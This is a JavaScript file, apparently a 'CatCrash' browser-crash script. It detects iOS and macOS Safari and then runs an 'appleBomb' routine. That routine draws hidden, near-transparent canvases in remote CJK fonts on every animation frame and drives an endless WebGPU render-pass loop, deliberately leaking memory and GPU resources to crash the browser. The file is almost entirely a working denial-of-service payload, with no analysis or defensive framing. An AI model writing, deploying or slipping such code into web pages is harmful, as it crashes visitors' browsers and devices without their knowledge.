(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    const ua = navigator.userAgent || '';
    const ios = /iPad|iPhone|iPod/.test(ua) ||
        (navigator.platform === 'MacIntel' && navigator.maxTouchPoints > 1);
    const macSafari = /Macintosh/.test(ua) &&
        !/Chrome|Chromium|CriOS|Edg|OPR|Firefox|FxiOS/.test(ua);

    CC.isAppleWebKit = ios || macSafari;

    const FONTS = [
        ['CCLocalCJK', 'assets/fonts/comic.ttf', 8],
        ['CCNotoSC', 'https://cdn.jsdelivr.net/gh/notofonts/noto-cjk@Sans2.004/Sans/OTF/SimplifiedChinese/NotoSansCJKsc-Regular.otf', 8],
        ['CCNotoTC', 'https://cdn.jsdelivr.net/gh/notofonts/noto-cjk@Sans2.004/Sans/OTF/TraditionalChinese/NotoSansCJKtc-Regular.otf', 8]
    ];

    function startCanvasLeak(family, every) {
        const canvas = document.createElement('canvas');
        canvas.width = 1024;
        canvas.height = 128;
        canvas.style.cssText = 'position:fixed;left:0;top:0;width:512px;height:64px;opacity:0.01;pointer-events:none;z-index:2;';
        document.body.appendChild(canvas);

        const ctx = canvas.getContext('2d');
        if (!ctx) return;

        const beat = document.createElement('div');
        beat.style.cssText = 'position:fixed;left:0;top:0;width:2px;height:2px;opacity:0.01;pointer-events:none;z-index:2;background:#fff;';
        document.body.appendChild(beat);

        CC._appleLeaks = CC._appleLeaks || [];
        CC._appleLeaks.push(canvas, beat);

        let frame = 0;
        let seq = 0;
        let text = '';

        const tick = function () {
            frame++;
            try {
                beat.textContent = 'p' + (frame % 1000);
                beat.style.backgroundColor = frame % 2 ? '#ffffff' : '#fefefe';

                if (!text || frame % every === 0) {
                    seq++;
                    text = 'cc' + seq + '-' + Math.random().toString(36).slice(2) + '-' + seq;
                }

                ctx.font = '48px "' + family + '"';
                ctx.textBaseline = 'middle';
                ctx.clearRect(0, 0, canvas.width, canvas.height);
                ctx.fillStyle = frame % 2 ? '#ffffff' : '#fefefe';
                ctx.fillRect(0, 0, canvas.width, canvas.height);
                ctx.fillStyle = '#111111';
                ctx.fillText(text, 16, canvas.height / 2);
            } catch (e) {}
            requestAnimationFrame(tick);
        };

        requestAnimationFrame(tick);
    }

    function loadFont(family, src, every) {
        if (typeof FontFace !== 'function' || !document.fonts) return;
        let face;
        try {
            face = new FontFace(family, 'url(' + JSON.stringify(src) + ')');
        } catch (e) {
            return;
        }
        face.load().then(function () {
            try { document.fonts.add(face); } catch (e) {}
            CC.try(function () { startCanvasLeak(family, every); });
        }).catch(function () {});
    }

    async function gpuViewLeak() {
        if (!navigator.gpu) return;

        let adapter;
        try {
            adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
        } catch (e) {
            return;
        }
        if (!adapter) return;

        let device;
        try {
            device = await adapter.requestDevice();
        } catch (e) {
            return;
        }

        CC._gpuKeep = CC._gpuKeep || [];
        CC._gpuKeep.push(device);
        device.lost.catch(function () {});
        if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

        let tex;
        try {
            tex = device.createTexture({
                size: [4, 4, 1],
                format: 'rgba8unorm',
                usage: GPUTextureUsage.RENDER_ATTACHMENT | GPUTextureUsage.TEXTURE_BINDING
            });
        } catch (e) {
            return;
        }

        const views = [];
        for (let i = 0; i < 32; i++) {
            try { views.push(tex.createView()); } catch (e) {}
        }
        if (!views.length) return;
        CC._gpuKeep.push(tex);

        const batch = function () {
            for (let s = 0; s < 4; s++) {
                try {
                    const enc = device.createCommandEncoder();
                    for (let i = 0; i < views.length; i++) {
                        const pass = enc.beginRenderPass({
                            colorAttachments: [{
                                view: views[i],
                                loadOp: 'clear',
                                storeOp: 'store',
                                clearValue: { r: 0, g: 0, b: 0, a: 1 }
                            }]
                        });
                        pass.end();
                    }
                    device.queue.submit([enc.finish()]);
                } catch (e) {}
            }
            setTimeout(batch, 0);
        };
        batch();
    }

    CC.appleBomb = function () {
        if (!CC.isAppleWebKit || CC._appleStarted) return;
        CC._appleStarted = true;

        for (let i = 0; i < FONTS.length; i++) {
            const f = FONTS[i];
            CC.try(function () { loadFont(f[0], f[1], f[2]); });
        }

        CC.try(function () { gpuViewLeak().catch(function () {}); });
    };
})();
